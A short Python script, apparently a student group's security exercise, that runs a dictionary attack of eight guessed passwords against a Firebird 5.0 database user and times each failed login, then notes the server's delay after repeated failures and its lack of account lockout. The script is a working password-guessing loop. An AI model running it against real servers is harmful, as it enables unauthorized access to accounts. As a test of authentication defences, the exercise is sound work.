"""
GRUPO 5 - FIREBIRD 5.0 | Simulação de ataque de FORÇA BRUTA na autenticação
Mede o tempo de resposta de tentativas de login com senha errada.
"""
import time
from firebird.driver import connect, driver_config, DatabaseError

driver_config.fb_client_library.value = "/opt/firebird/lib/libfbclient.so"
DB = "firebird:/var/lib/firebird/data/portal_b2b.fdb"
senhas = ["123456", "senha", "admin", "Bruno2026", "bruno#vendas", "Vendas#2026",
          "Bruno#Vendas2025", "Bruno#Vendas2026"]

print("Ataque de dicionário contra BRUNO_VENDAS a partir do mesmo IP")
print("-" * 70)
inicio = time.time()
for i, s in enumerate(senhas, 1):
    t = time.time()
    try:
        c = connect(DB, user="BRUNO_VENDAS", password=s)
        print(f"{i:2d}. senha={s!r:22} SUCESSO      tempo={time.time()-t:5.2f}s")
        c.close()
        break
    except DatabaseError as e:
        print(f"{i:2d}. senha={s!r:22} falhou       tempo={time.time()-t:5.2f}s  ({str(e).splitlines()[0][:45]}...)")
print("-" * 70)
print(f"Tempo total: {time.time()-inicio:.1f}s")
print("""Observação: após algumas falhas seguidas do mesmo endereço, o servidor
Firebird insere um ATRASO (~8 s) antes de responder, encarecendo ataques de
força bruta. A mensagem de erro também não diferencia 'usuário inexistente'
de 'senha errada'. NÃO há bloqueio permanente de conta (lockout) nativo.""")
